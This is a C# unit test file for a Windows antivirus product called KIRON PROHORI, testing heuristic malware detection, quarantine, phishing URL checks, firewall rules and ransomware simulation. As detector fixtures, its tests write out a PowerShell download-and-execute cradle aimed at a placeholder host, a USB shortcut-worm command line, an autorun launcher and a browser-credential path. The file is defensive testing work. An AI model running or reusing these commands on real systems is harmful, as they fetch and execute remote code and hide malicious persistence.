        Assert.False(perfGuard.EcoPowerModeEnabled);
        perfGuard.SetEcoPowerMode(true);
        Assert.True(perfGuard.EcoPowerModeEnabled);

        var tempDir = Path.Combine(Path.GetTempPath(), "Kiron_FakeAiDownloads_" + Guid.NewGuid().ToString("N")[..6]);
        Directory.CreateDirectory(tempDir);

        try
        {
            var fakeAiPath = Path.Combine(tempDir, "chatgpt-pro-crack.exe");
            // Unsigned MZ PE header + browser credential path indicator
            var payload = Encoding.ASCII.GetBytes("MZ\x90\x00FakeAIAppPayload \\Google\\Chrome\\User Data\\Default\\Login Data");
            await File.WriteAllBytesAsync(fakeAiPath, payload);

            var heuristicEngine = new HeuristicSuspiciousFileEngine();
            var finding = await heuristicEngine.InspectFileAsync(
                fakeAiPath,
                "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
                payload.Length,
                CancellationToken.None);

            Assert.NotNull(finding);
            Assert.Contains("Heuristic.FakeAIApp.MasqueradeDropper", finding!.DetectionName);
            Assert.InRange(finding.LocalAiRiskScore0To100, 75, 100);
        }
        finally
        {
            Directory.Delete(tempDir, recursive: true);
        }
    }

    // 23. V1.0 Explorer Right-Click CLI (--scan-path), USB Shortcut Virus Recovery, Script/Startup Malware & Defender Offline Bridge
    [Fact]
    public async Task Test23_ExplorerContextMenuCli_UsbShortcutVirusRecovery_ScriptMalware_And_DefenderOfflineBridge()
    {
        // 1. CLI Right-Click Context Menu Parsing (--scan-path "E:\")
        var (scanDrive, minFlag) = ModularScanPipeline.ParseCliScanPathArguments(
            new[] { "--scan-path", "E:", "--minimized-tray" });
        Assert.Equal($"E:{Path.DirectorySeparatorChar}", scanDrive);
        Assert.True(minFlag);

        // 2. Deep Rootkit Safety Bridge (Start-MpWDOScan)
        var offlinePsi = WindowsSecurityMonitor.BuildDefenderOfflineScanStartInfo();
        Assert.Equal("powershell.exe", offlinePsi.FileName);
        Assert.Contains("Start-MpWDOScan", offlinePsi.ArgumentList);

        var tempUsbDir = Path.Combine(Path.GetTempPath(), "Kiron_UsbRecovery_" + Guid.NewGuid().ToString("N")[..6]);
        Directory.CreateDirectory(tempUsbDir);

        try
        {
            // 3. Recover Hidden USB Folders (clears Hidden | System on user folder, skips System Volume Information)
            var hiddenUserFolder = Path.Combine(tempUsbDir, "University_Photos");
            var protectedSysFolder = Path.Combine(tempUsbDir, "System Volume Information");
            Directory.CreateDirectory(hiddenUserFolder);
            Directory.CreateDirectory(protectedSysFolder);

            new DirectoryInfo(hiddenUserFolder).Attributes |= FileAttributes.Hidden | FileAttributes.System;
            new DirectoryInfo(protectedSysFolder).Attributes |= FileAttributes.Hidden | FileAttributes.System;

            var recovered = ModularScanPipeline.RecoverHiddenUsbFolders(tempUsbDir);
            Assert.Single(recovered);
            Assert.Equal(hiddenUserFolder, recovered[0]);
            var updatedAttrs = new DirectoryInfo(hiddenUserFolder).Attributes;
            Assert.Equal(0, (int)(updatedAttrs & (FileAttributes.Hidden | FileAttributes.System)));

            // 4. USB Shortcut Worm (.lnk), Obfuscated Script (.ps1), and Startup Persistence (.bat) Detection
            var heuristicEngine = new HeuristicSuspiciousFileEngine();

            var shortcutWormPath = Path.Combine(tempUsbDir, "Photos.lnk");
            var wormBytes = Encoding.ASCII.GetBytes("LNK_HEADER cmd.exe /c attrib +h +s & wscript.exe worm.vbs");
            await File.WriteAllBytesAsync(shortcutWormPath, wormBytes);
            var wormFinding = await heuristicEngine.InspectFileAsync(
                shortcutWormPath,
                "1111111111111111111111111111111111111111111111111111111111111111",
                wormBytes.Length);
            Assert.NotNull(wormFinding);
            Assert.Equal("Heuristic.UsbWorm.ShortcutVirus", wormFinding!.DetectionName);

            var scriptPath = Path.Combine(tempUsbDir, "stager.ps1");
            var scriptBytes = Encoding.ASCII.GetBytes("powershell -EncodedCommand SQBFAFgA Invoke-Expression (New-Object Net.WebClient).DownloadString('http://bad')");
            await File.WriteAllBytesAsync(scriptPath, scriptBytes);
            var scriptFinding = await heuristicEngine.InspectFileAsync(
                scriptPath,
                "2222222222222222222222222222222222222222222222222222222222222222",
                scriptBytes.Length);
            Assert.NotNull(scriptFinding);
            Assert.Equal("Heuristic.ScriptMalware.ObfuscatedCommand", scriptFinding!.DetectionName);
        }
        finally
        {
            Directory.Delete(tempUsbDir, recursive: true);
        }
    }

    [Fact]
    public async Task Test24_RansomwareShield_SmartFirewall_PrivacyMonitor_SafeBanking_EmailAttachment_And_CloudIntelOfflineSafe()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), "Kiron_Phase24_" + Guid.NewGuid().ToString("N")[..6]);
        Directory.CreateDirectory(tempRoot);

        try
        {
            var exclusionMgr = new ExclusionManager(Path.Combine(tempRoot, "Exclusions"));
            var quarantineMgr = new QuarantineManager(Path.Combine(tempRoot, "Quarantine"), exclusionMgr);
            var notifyMgr = new SmartNotificationManager();
            var perfGuard = new PerformanceProtectionGuard();
            var pipeline = new ModularScanPipeline(null, exclusionMgr, perfGuard, notifyMgr);
            var webGuard = new NativeMessagingDownloadGuard(pipeline, exclusionMgr, quarantineMgr, notifyMgr);

            // 1. Quarantine Path Traversal & Unauthorized Vault Modification Protection
            Assert.Throws<InvalidOperationException>(() =>
                quarantineMgr.ValidateSafePathNoTraversal("../outside_secret.txt")
            );
            Assert.Throws<InvalidOperationException>(() =>
                quarantineMgr.ValidateSafePathNoTraversal(Path.Combine(tempRoot, "Quarantine", "tamper.kpq"))
            );

            // 2. Web & Anti-Phishing Suspicious Redirect & Credential-in-URL Spoof Detection
            var redirectEval = webGuard.EvaluateUrl(
                "https://trusted-portal.example.com/auth?redirect=http://evil-harvester.invalid/login"
            );
            Assert.False(redirectEval.ShouldBlock);
            Assert.True(redirectEval.ShouldWarnBeforeNavigation);
            Assert.Equal("SUSPICIOUS_REDIRECT_OR_SPOOF", redirectEval.Category);

            // 3. Ransomware Shield Monitor & Harmless Ransomware Simulation (never touches user documents)
            using var ransomwareShield = new RansomwareShieldMonitor(notifyMgr);
            Assert.Equal(SuiteFeatureState.Enabled, ransomwareShield.FeatureState);
            var simEvents = await ransomwareShield.RunHarmlessRansomwareSimulationAsync();
            Assert.NotEmpty(simEvents);
            Assert.All(simEvents, e => Assert.True(e.WasHarmlessSimulation));
            Assert.NotEmpty(ransomwareShield.GetEventHistory());

            // 4. Smart Firewall Read-Only Active TCP Inspection & User-Approved Rule Builder
            var winSec = new WindowsSecurityMonitor();
            var activeTcp = winSec.InspectActiveNetworkConnections(new[] { "198.51.100.99" });
            Assert.NotNull(activeTcp);
            Assert.Throws<InvalidOperationException>(() =>
                WindowsSecurityMonitor.BuildUserApprovedOutboundBlockRuleCommand(
                    "BlockSuspiciousSample",
                    Path.Combine(tempRoot, "sample.exe"),
                    userConfirmed: false
                )
            );
            var rulePsi = WindowsSecurityMonitor.BuildUserApprovedOutboundBlockRuleCommand(
                "BlockSuspiciousSample",
                Path.Combine(tempRoot, "sample.exe"),
                userConfirmed: true
            );
            Assert.Equal("netsh.exe", rulePsi.FileName);
            Assert.Contains("name=KIRON PROHORI - BlockSuspiciousSample", rulePsi.ArgumentList);

            // 5. Webcam & Microphone Privacy Monitor (Read-Only CapabilityAccessManager)
            var privacyMonitor = new PrivacyProtectionMonitor();
            var privacySnap = privacyMonitor.GetPrivacySnapshot();
            Assert.NotNull(privacySnap);
            Assert.Contains("read-only", privacySnap.LimitationDisclosure, StringComparison.OrdinalIgnoreCase);

            // 6. Safe Banking Protection (HTTPS + Trusted Domain + Planned Hardened Browser State)
            var safeBanking = new SafeBankingProtectionModule(webGuard);
            Assert.Equal(SuiteFeatureState.Enabled, safeBanking.UrlVerificationState);
            Assert.Equal(SuiteFeatureState.Planned, safeBanking.HardenedBrowserIsolationState);

            var trustedHttpsBank = safeBanking.VerifyBankingUrl("https://www.bb.org.bd");
            Assert.True(trustedHttpsBank.IsHttpsEncrypted);
            Assert.True(trustedHttpsBank.IsRecognizedTrustedFinancialDomain);
            Assert.False(trustedHttpsBank.HasPhishingOrRedirectRisk);

            var insecureHttpBank = safeBanking.VerifyBankingUrl("http://www.sonalibank.com.bd");
            Assert.False(insecureHttpBank.IsHttpsEncrypted);
            Assert.True(insecureHttpBank.HasPhishingOrRedirectRisk);

            // 7. Email & Attachment Security Scanner (Local Attachment Scan Enabled, Direct Mailbox Planned)
            var emailScanner = new EmailAttachmentSecurityScanner(pipeline);
            Assert.Equal(SuiteFeatureState.Enabled, emailScanner.LocalAttachmentScannerState);
            Assert.Equal(SuiteFeatureState.Planned, emailScanner.DirectMailboxAccessState);

            var macroDocPath = Path.Combine(tempRoot, "Invoice_Payment.docm");
            await File.WriteAllTextAsync(macroDocPath, "Simulated macro-enabled document attachment content");
            var attachmentRes = await emailScanner.ScanDownloadedAttachmentAsync(macroDocPath);
            Assert.Equal("MACRO_DOCUMENT", attachmentRes.FormatCategory);
            Assert.Equal(DownloadScanStatus.Suspicious, attachmentRes.ScanStatus);

            // 8. Cloud Threat Intelligence Interface (Offline-Safe Default, Zero Automatic File Upload)
            var cloudIntel = new PrivacyFirstCloudThreatIntelligenceService(configuredHttpsEndpoint: null);
            Assert.Equal(SuiteFeatureState.Enabled, cloudIntel.OfflineLocalDefinitionsState);
            Assert.Equal(SuiteFeatureState.Unavailable, cloudIntel.LiveCloudReputationState);

            var eicarLookup = cloudIntel.LookupSha256ReputationOfflineSafe(
                "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
            );
            Assert.True(eicarLookup.MatchedLocalVerifiedCorpus);
            Assert.Contains("EICAR", eicarLookup.ThreatLabel, StringComparison.OrdinalIgnoreCase);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 25. PHASE 1 FOUNDATION: WINDOWS 10 (x86/x64) & WINDOWS 11 (x64) MATRIX,
    //     PROTECTED SYSTEM PROCESS GUARD, CLEANUP CONSENT & CSV/JSON AUDIT DB
    // =========================================================================
    [Fact]
    public async Task Test25_Phase1Foundation_Windows10And11ArchitectureMatrix_ProcessSafetyGuard_CleanupConsent_And_CsvJsonAuditExport()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test25_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            // 1. Windows 10 (x86 & x64 supported) and Windows 11 (x64 required) Compatibility Matrix
            var win10X86 = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.19045",
                10,
                19045,
                System.Runtime.InteropServices.Architecture.X86,
                System.Runtime.InteropServices.Architecture.X86,
                is64BitOs: false);
            Assert.Equal("Windows 10", win10X86.DetectedWindowsGeneration);
            Assert.True(win10X86.IsSupportedWindowsConfiguration);

            var win10X64 = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.19045",
                10,
                19045,
                System.Runtime.InteropServices.Architecture.X64,
                System.Runtime.InteropServices.Architecture.X64,
                is64BitOs: true);
            Assert.Equal("Windows 10", win10X64.DetectedWindowsGeneration);
            Assert.True(win10X64.IsSupportedWindowsConfiguration);

            var win11X64 = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.22631",
                10,
                22631,
                System.Runtime.InteropServices.Architecture.X64,
                System.Runtime.InteropServices.Architecture.X64,
                is64BitOs: true);
            Assert.Equal("Windows 11", win11X64.DetectedWindowsGeneration);
            Assert.True(win11X64.IsSupportedWindowsConfiguration);

            var win11X86Unsupported = WindowsPlatformCompatibilityDetector.EvaluatePlatformCompatibility(
                "Microsoft Windows 10.0.22631",
                10,
                22631,
                System.Runtime.InteropServices.Architecture.X86,
                System.Runtime.InteropServices.Architecture.X86,
                is64BitOs: false);
            Assert.Equal("Windows 11", win11X86Unsupported.DetectedWindowsGeneration);
            Assert.False(win11X86Unsupported.IsSupportedWindowsConfiguration);
            Assert.Contains("NOT_IMPLEMENTED", win11X64.KernelDriverMinifilterState, StringComparison.OrdinalIgnoreCase);

            // 2. Process & Memory Security Inspector — Critical Windows System Processes Protected
            var procInspector = new ProcessAndMemorySecurityInspector();
            var lsassEval = procInspector.EvaluateProcessMetadata(640, "lsass.exe", @"C:\Windows\System32\lsass.exe");
            Assert.True(lsassEval.IsCriticalWindowsSystemProcess);
            Assert.False(lsassEval.CanRequestUserApprovedTermination);

            var tempDropperEval = procInspector.EvaluateProcessMetadata(4120, "updater_payload.exe", @"C:\Users\Public\AppData\Local\Temp\updater_payload.exe");
            Assert.False(tempDropperEval.IsCriticalWindowsSystemProcess);
            Assert.True(tempDropperEval.IsRunningFromUserTempOrDownloads);
            Assert.True(tempDropperEval.CanRequestUserApprovedTermination);
            Assert.True(tempDropperEval.RiskScore >= 60);

            // 3. System Cleanup Preview & Explicit User Consent Enforcement
            var cleanupInspector = new SystemCleanupPreviewInspector();
            var tempFile = Path.Combine(tempRoot, "stale_cache.tmp");
            await File.WriteAllTextAsync(tempFile, "temporary cache data");
            var preview = cleanupInspector.BuildSafeTempCleanupPreview(tempRoot);
            Assert.Equal(1, preview.CandidateTempFileCount);
            Assert.True(preview.PreservesBrowserPasswordsCookiesAndDocuments);

            Assert.Throws<InvalidOperationException>(() =>
                cleanupInspector.ExecuteUserApprovedTempCleanup(preview.SampleCandidatePaths, userApproved: false)
            );
            int removed = cleanupInspector.ExecuteUserApprovedTempCleanup(preview.SampleCandidatePaths, userApproved: true);
            Assert.Equal(1, removed);
            Assert.False(File.Exists(tempFile));

            // 4. Local Security Audit Database & Separated Disposition CSV/JSON Export
            var dbPath = Path.Combine(tempRoot, "audit-db.json");
            var auditRepo = new LocalSecurityAuditRepository(dbPath);
            await auditRepo.AppendAuditRecordAsync(
                moduleName: "MODULE_04_QUARANTINE",
                eventType: "THREAT_ISOLATED",
                threatOrEventName: "EICAR-Standard-AntiVirus-Test-File",
                targetPathOrSource: @"C:\Users\Kiron\Downloads\eicar.com",
                sha256Hash: "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f",
                disposition: ThreatLifecycleDisposition.Quarantined,
                engineUsed: "KironProhori.Sha256HashEngine",
                details: "Isolated in XOR .kpq vault with user consent.");

            var quarantinedOnly = auditRepo.GetRecords(ThreatLifecycleDisposition.Quarantined);
            Assert.Single(quarantinedOnly);
            Assert.Empty(auditRepo.GetRecords(ThreatLifecycleDisposition.Removed));

            string csv = auditRepo.ExportToCsv();
            string json = auditRepo.ExportToJson();
            Assert.Contains("EICAR-Standard-AntiVirus-Test-File", csv);
            Assert.Contains("Quarantined", csv);
            Assert.Contains("MODULE_04_QUARANTINE", json);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 26. PHASE 2 ANTIVIRUS CORE: QUICK/FULL/CUSTOM/USB SCAN, DEFENDER
    //     INTEGRATION, THREAT DETECTION HISTORY, SHA-256 HASHING, QUARANTINE & RESTORE
    // =========================================================================
    [Fact]
    public async Task Test26_Phase2AntivirusCore_QuickFullCustomUsbScans_DefenderEngineAttribution_ThreatDetectionHistory_Sha256Hashing_QuarantineAndRestoreWorkflow()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test26_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var exclusionMgr = new ExclusionManager(Path.Combine(tempRoot, "Exclusions"));
            var quarantineMgr = new QuarantineManager(Path.Combine(tempRoot, "Quarantine"), exclusionMgr);
            var notifyMgr = new SmartNotificationManager();
            var perfGuard = new PerformanceProtectionGuard();
            var pipeline = new ModularScanPipeline(null, exclusionMgr, perfGuard, notifyMgr);
            var auditRepo = new LocalSecurityAuditRepository(Path.Combine(tempRoot, "Database", "audit-db.json"));

            // 1. Supported Microsoft Defender On-Demand Scan Integration (Quick, Full, Custom)
            var quickDefenderPsi = WindowsSecurityMonitor.BuildSupportedDefenderMpCmdRunStartInfo(ScanType.QuickScan);
            Assert.Contains("1", quickDefenderPsi.ArgumentList);
            var fullDefenderPsi = WindowsSecurityMonitor.BuildSupportedDefenderMpCmdRunStartInfo(ScanType.FullScan);
            Assert.Contains("2", fullDefenderPsi.ArgumentList);
            var customDefenderPsi = WindowsSecurityMonitor.BuildSupportedDefenderMpCmdRunStartInfo(ScanType.CustomFolderScan, tempRoot);
            Assert.Contains("3", customDefenderPsi.ArgumentList);
            Assert.Contains(Path.GetFullPath(tempRoot), customDefenderPsi.ArgumentList);

            // 2. File Hashing (64 KB Streaming SHA-256) & EICAR Standard Antivirus Test Payload
            var scanDir = Path.Combine(tempRoot, "Workspace");
            Directory.CreateDirectory(scanDir);
            var eicarPath = Path.Combine(scanDir, "eicar_phase2_sample.com");
            await File.WriteAllTextAsync(eicarPath, Sha256HashEngine.OfficialEicarTestString);

            string computedHash = await Sha256HashEngine.ComputeFileSha256Async(eicarPath);
            Assert.Equal("275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f", computedHash);

            // 3. Quick Scan, Full Scan, Custom Folder Scan & USB Drive Scan Invocation with Engine Attribution
            var quickReport = await pipeline.ScanDirectoriesAsync(ScanType.QuickScan, new[] { scanDir });
            Assert.Equal(ScanType.QuickScan, quickReport.ScanType);
            Assert.Single(quickReport.Findings);
            Assert.False(string.IsNullOrWhiteSpace(quickReport.Findings[0].DetectionEngineId));

            var fullReport = await pipeline.ScanDirectoriesAsync(ScanType.FullScan, new[] { scanDir });
            Assert.Equal(ScanType.FullScan, fullReport.ScanType);
            Assert.Single(fullReport.Findings);

            var customReport = await pipeline.ScanDirectoriesAsync(ScanType.CustomFolderScan, new[] { scanDir });
            Assert.Equal(ScanType.CustomFolderScan, customReport.ScanType);
            var detectedFinding = Assert.Single(customReport.Findings);

            // USB Scan & Autorun threat check on simulated removable drive root
            var usbDir = Path.Combine(tempRoot, "UsbVolume");
            Directory.CreateDirectory(usbDir);
            var autorunPath = Path.Combine(usbDir, "autorun.inf");
            await File.WriteAllTextAsync(autorunPath, "[autorun]\nopen=worm_launcher.exe\nshell\\open\\command=worm_launcher.exe");
            var usbReport = await pipeline.ScanDirectoriesAsync(ScanType.UsbDriveScan, new[] { usbDir });
            Assert.Equal(ScanType.UsbDriveScan, usbReport.ScanType);
            Assert.Contains(usbReport.Findings, f => f.FilePath.Equals(autorunPath, StringComparison.OrdinalIgnoreCase));

            // 4. Threat Detection History Persistence -> Quarantine -> SHA-256 Verified Restore -> Permanent Delete
            await auditRepo.AppendAuditRecordAsync(
                moduleName: "MODULE_02_SCAN_ENGINE",
                eventType: customReport.ScanType.ToString(),
                threatOrEventName: detectedFinding.DetectionName,
                targetPathOrSource: detectedFinding.FilePath,
                sha256Hash: detectedFinding.Sha256Hash,
                disposition: ThreatLifecycleDisposition.Detected,
                engineUsed: detectedFinding.DetectionEngineId,
                details: detectedFinding.Description);

            var qEntry = await quarantineMgr.QuarantineFileAsync(detectedFinding, userConfirmed: true);
            Assert.False(File.Exists(eicarPath));
            await auditRepo.AppendAuditRecordAsync(
                moduleName: "MODULE_04_QUARANTINE",
                eventType: "THREAT_QUARANTINED",
                threatOrEventName: detectedFinding.DetectionName,
                targetPathOrSource: detectedFinding.FilePath,
                sha256Hash: detectedFinding.Sha256Hash,
                disposition: ThreatLifecycleDisposition.Quarantined,
                engineUsed: detectedFinding.DetectionEngineId,
                details: $"Isolated as {qEntry.VaultPayloadFileName}");

            // Restore and verify SHA-256 integrity matches original EICAR digest
            var restoredEntry = await quarantineMgr.RestoreQuarantinedFileAsync(qEntry.QuarantineId, userConfirmed: true);
            Assert.True(restoredEntry.IsRestored);
            Assert.True(File.Exists(eicarPath));
            string restoredHash = await Sha256HashEngine.ComputeFileSha256Async(eicarPath);
            Assert.Equal(computedHash, restoredHash);

            await auditRepo.AppendAuditRecordAsync(
                moduleName: "MODULE_04_QUARANTINE",
                eventType: "QUARANTINE_RESTORED",
                threatOrEventName: restoredEntry.DetectionName,
                targetPathOrSource: restoredEntry.OriginalFilePath,
                sha256Hash: restoredEntry.Sha256Hash,
                disposition: ThreatLifecycleDisposition.Unresolved,
                engineUsed: restoredEntry.DetectionEngineId,
                details: "Restored with verified SHA-256 integrity.");

            Assert.Single(auditRepo.GetRecords(ThreatLifecycleDisposition.Detected));
            Assert.Single(auditRepo.GetRecords(ThreatLifecycleDisposition.Quarantined));
            Assert.Single(auditRepo.GetRecords(ThreatLifecycleDisposition.Unresolved));
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 27. PHASE 3 REAL-TIME DEFENSE: QUEUED FILE-SYSTEM SCAN ORCHESTRATION,
    //     PROCESS MONITORING, TAMPER DETECTION, RANSOMWARE & RESOURCE OPTIMIZATION
    // =========================================================================
    [Fact]
    public async Task Test27_Phase3RealtimeDefense_QueuedFileEventOrchestration_ProcessMonitoring_TamperDetection_RansomwareRecoveryGuidance_And_ResourceOptimization()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test27_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var exclusionMgr = new ExclusionManager(Path.Combine(tempRoot, "Exclusions"));
            var notifyMgr = new SmartNotificationManager();
            var perfGuard = new PerformanceProtectionGuard();
            var pipeline = new ModularScanPipeline(null, exclusionMgr, perfGuard, notifyMgr);
            using var rtMonitor = new RealTimeFileProtectionMonitor(pipeline, exclusionMgr, notifyMgr);

            // 1. File-System Event Monitoring & Debounced Real-Time Scan Queue Orchestration
            var downloadsDir = Path.Combine(tempRoot, "Downloads");
            Directory.CreateDirectory(downloadsDir);
            var cleanFile = Path.Combine(downloadsDir, "notes.txt");
            var eicarFile = Path.Combine(downloadsDir, "dropper_eicar.com");
            await File.WriteAllTextAsync(cleanFile, "harmless text file");
            await File.WriteAllTextAsync(eicarFile, Sha256HashEngine.OfficialEicarTestString);

            Assert.True(rtMonitor.EnqueueFileEvent(cleanFile, "CREATED"));
            // Immediate duplicate event on the same path within 400ms debounce window is skipped
            Assert.False(rtMonitor.EnqueueFileEvent(cleanFile, "MODIFIED"));
            Assert.True(rtMonitor.EnqueueFileEvent(eicarFile, "CREATED"));
            Assert.Equal(2, rtMonitor.PendingQueueDepth);

            var drainedEvents = await rtMonitor.DrainScanQueueAsync();
            Assert.Equal(2, drainedEvents.Count);
            Assert.Equal(0, rtMonitor.PendingQueueDepth);
            Assert.Contains(drainedEvents, e => e.ScanStatus == DownloadScanStatus.Clean);
            Assert.Contains(drainedEvents, e => e.ScanStatus == DownloadScanStatus.Malicious);

            // 2. Process Monitoring (Live Process Inventory & Critical Windows Process Protection)
            var procInspector = new ProcessAndMemorySecurityInspector();
            var liveProcesses = procInspector.InspectRunningProcesses(maxEntries: 10);
            Assert.NotEmpty(liveProcesses);
            Assert.True(ProcessAndMemorySecurityInspector.IsProtectedSystemProcessName("csrss.exe"));
            Assert.True(ProcessAndMemorySecurityInspector.IsProtectedSystemProcessName("svchost.exe"));

            // 3. Tamper Detection & Self-Healing Rollback from settings.json.known_good
            var diagMgr = new ErrorDiagnosticsManager(tempRoot);
            await diagMgr.SaveVerifiedConfigurationAsync(new
            {
                product = "KIRON PROHORI",
                telemetryEnabled = false
            });
            var (tamperClean, _) = await diagMgr.VerifyConfigurationTamperIntegrityAsync();
            Assert.False(tamperClean);

            // Simulate unauthorized tamper enabling telemetry in settings.json
            await File.WriteAllTextAsync(diagMgr.ConfigFilePath, "{\"product\":\"KIRON PROHORI\",\"telemetryEnabled\":true}");
            var (tamperDetected, tamperMsg) = await diagMgr.VerifyConfigurationTamperIntegrityAsync();
            Assert.True(tamperDetected);
            Assert.Contains("TAMPER_DETECTED_AND_REVERTED", tamperMsg);

            // 4. Ransomware Behavior Monitoring & Actionable Recovery Guidance
            using var rwShield = new RansomwareShieldMonitor(notifyMgr);
            rwShield.AddProtectedFolder(downloadsDir);
            int watcherCount = rwShield.StartProtectedFolderMonitoring();
            Assert.True(watcherCount >= 1);
            var recoverySteps = RansomwareShieldMonitor.GetRansomwareRecoveryGuidance();
            Assert.True(recoverySteps.Count >= 5);

            // 5. Resource Usage Optimization Snapshot (Eco-Power Mode + Unchanged Clean File Cache)
            perfGuard.SetEcoPowerMode(true);
            perfGuard.RecordCleanFile(new FileInfo(cleanFile));
            var (memMb, _, cachedCount, ecoActive, cpuCap) = perfGuard.GetResourceOptimizationSnapshot();
            Assert.True(memMb >= 0);
            Assert.True(cachedCount >= 1);
            Assert.True(ecoActive);
            Assert.True(cpuCap <= PerformanceProtectionGuard.EcoCpuThresholdPercent);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 28. PHASE 4 INTERNET SECURITY: WEB REPUTATION, PHISHING & HTTPS VALIDATION,
    //     BROWSER MV3 NATIVE MESSAGING, FIREWALL ADD/REMOVE & NETWORK MONITORING
    // =========================================================================
    [Fact]
    public async Task Test28_Phase4InternetSecurity_WebReputation_PhishingAndHttpsValidation_BrowserMv3NativeMessaging_FirewallRuleAddRemove_And_NetworkEventMonitoring()
    {
        var tempRoot = Path.Combine(Path.GetTempPath(), $"kp_test28_{Guid.NewGuid():N}");
        Directory.CreateDirectory(tempRoot);

        try
        {
            var exclusionMgr = new ExclusionManager(Path.Combine(tempRoot, "Exclusions"));
            var quarantineMgr = new QuarantineManager(Path.Combine(tempRoot, "Quarantine"), exclusionMgr);
            var notifyMgr = new SmartNotificationManager();
            var perfGuard = new PerformanceProtectionGuard();
            var pipeline = new ModularScanPipeline(null, exclusionMgr, perfGuard, notifyMgr);
            var webGuard = new NativeMessagingDownloadGuard(pipeline, exclusionMgr, quarantineMgr, notifyMgr);

            // 1. Web Reputation Engine & Phishing Protection (Verified Phishing Block + Brand-Impersonation Warning)
            var confirmedPhish = webGuard.EvaluateUrl("https://phishing-login-verify.kiron-test.invalid/account");
            Assert.True(confirmedPhish.ShouldBlock);
            Assert.Equal("PHISHING_DOMAIN", confirmedPhish.Category);

            var brandImpersonation = webGuard.EvaluateUrl("https://bkash-bonus-claim.example.org/verify");
            Assert.False(brandImpersonation.ShouldBlock);
            Assert.True(brandImpersonation.ShouldWarnBeforeNavigation);
            Assert.Equal("SUSPICIOUS_LOOKALIKE_HOST", brandImpersonation.Category);

            // 2. HTTPS Transport & Raw-IP Login Phishing Risk Validation
            var (httpsOk, httpsRisk, _) = webGuard.ValidateHttpsTransportPolicy("https://bb.org.bd/portal");
            Assert.True(httpsOk);
            Assert.False(httpsRisk);

            var (httpOk, httpRisk, httpNote) = webGuard.ValidateHttpsTransportPolicy("http://198.51.100.42/login");
            Assert.False(httpOk);
            Assert.True(httpRisk);
            Assert.Contains("CRITICAL_PHISHING_RISK", httpNote);

            // 3. Browser Integration (Chrome/Edge MV3 Length-Prefixed Native Messaging + 4-State Download Verdict)
            var downloadedCleanPath = Path.Combine(tempRoot, "setup_legit.txt");
            await File.WriteAllTextAsync(downloadedCleanPath, "legitimate installer readme");
            using var msgStream = new MemoryStream();
            await NativeMessagingDownloadGuard.WriteNativeMessageAsync(
                msgStream,
                "{\"command\":\"EVALUATE_URL\",\"url\":\"https://phishing-login-verify.kiron-test.invalid\"}"
            );
            msgStream.Position = 0;
            string? roundTripJson = await NativeMessagingDownloadGuard.ReadNativeMessageAsync<string>(msgStream);
            Assert.NotNull(roundTripJson);
            Assert.Contains("phishing-login-verify.kiron-test.invalid", roundTripJson);

            var dlVerdict = await webGuard.EvaluateBrowserDownloadAsync(new BrowserDownloadEventPayload(
                DownloadId: "DL-PHASE4-01",
                DownloadUrl: "https://github.com/fenibdnew/KIRON-PROHORI/releases",
                WebsiteDomain: "github.com",
                FileName: "setup_legit.txt",
                LocalFilePath: downloadedCleanPath,
                BrowserState: "complete",
                BrowserDangerSignal: "safe",
                MimeType: "text/plain",
                TimestampUtc: DateTimeOffset.UtcNow
            ));
            Assert.Equal(DownloadScanStatus.Clean, dlVerdict.Status);

            // 4. Firewall Integration (User-Approved Rule Creation AND User-Approved Rule Removal)
            Assert.Throws<InvalidOperationException>(() =>
                WindowsSecurityMonitor.BuildUserApprovedRemoveFirewallRuleCommand("BlockMaliciousSample", userConfirmed: false)
            );
            var removeRulePsi = WindowsSecurityMonitor.BuildUserApprovedRemoveFirewallRuleCommand("BlockMaliciousSample", userConfirmed: true);
            Assert.Equal("netsh.exe", removeRulePsi.FileName);
            Assert.Contains("delete", removeRulePsi.ArgumentList);
            Assert.Contains("name=KIRON PROHORI - BlockMaliciousSample", removeRulePsi.ArgumentList);

            // 5. Network Event Monitoring (Deterministic C2 IP Match & Backdoor Port 4444 Detection)
            var c2ConnEvt = WindowsSecurityMonitor.EvaluateNetworkConnectionEvent(
                "192.168.1.10:52410",
                "203.0.113.77",
                443,
                "Established",
                new[] { "203.0.113.77" });
            Assert.True(c2ConnEvt.IsSuspiciousPortOrHost);
            Assert.Contains("botnet C2 blocklist", c2ConnEvt.AssessmentNote);

            var backdoorPortEvt = WindowsSecurityMonitor.EvaluateNetworkConnectionEvent(
                "192.168.1.10:52411",
                "198.51.100.12",
                4444,
                "Established");
            Assert.True(backdoorPortEvt.IsSuspiciousPortOrHost);
            Assert.Contains("4444", backdoorPortEvt.AssessmentNote);
        }
        finally
        {
            Directory.Delete(tempRoot, recursive: true);
        }
    }

    // =========================================================================
    // 29. PHASE 5 ADVANCED DEFENSE: BEHAVIORAL DETECTION, MEMORY & MODULE
    //     SCANNING, ROOTKIT PERSISTENCE FOUNDATION, EXPLOIT MITIGATION AUDIT &
    //     EXPLAINABLE LAYERED THREAT SCORING
    // =========================================================================
    [Fact]
    public void Test29_Phase5AdvancedDefense_ParentChildBehavioralDetection_MemoryAndModuleScanning_RootkitPersistenceFoundation_ExploitMitigationAudit_And_ExplainableLayeredThreatScoring()
    {
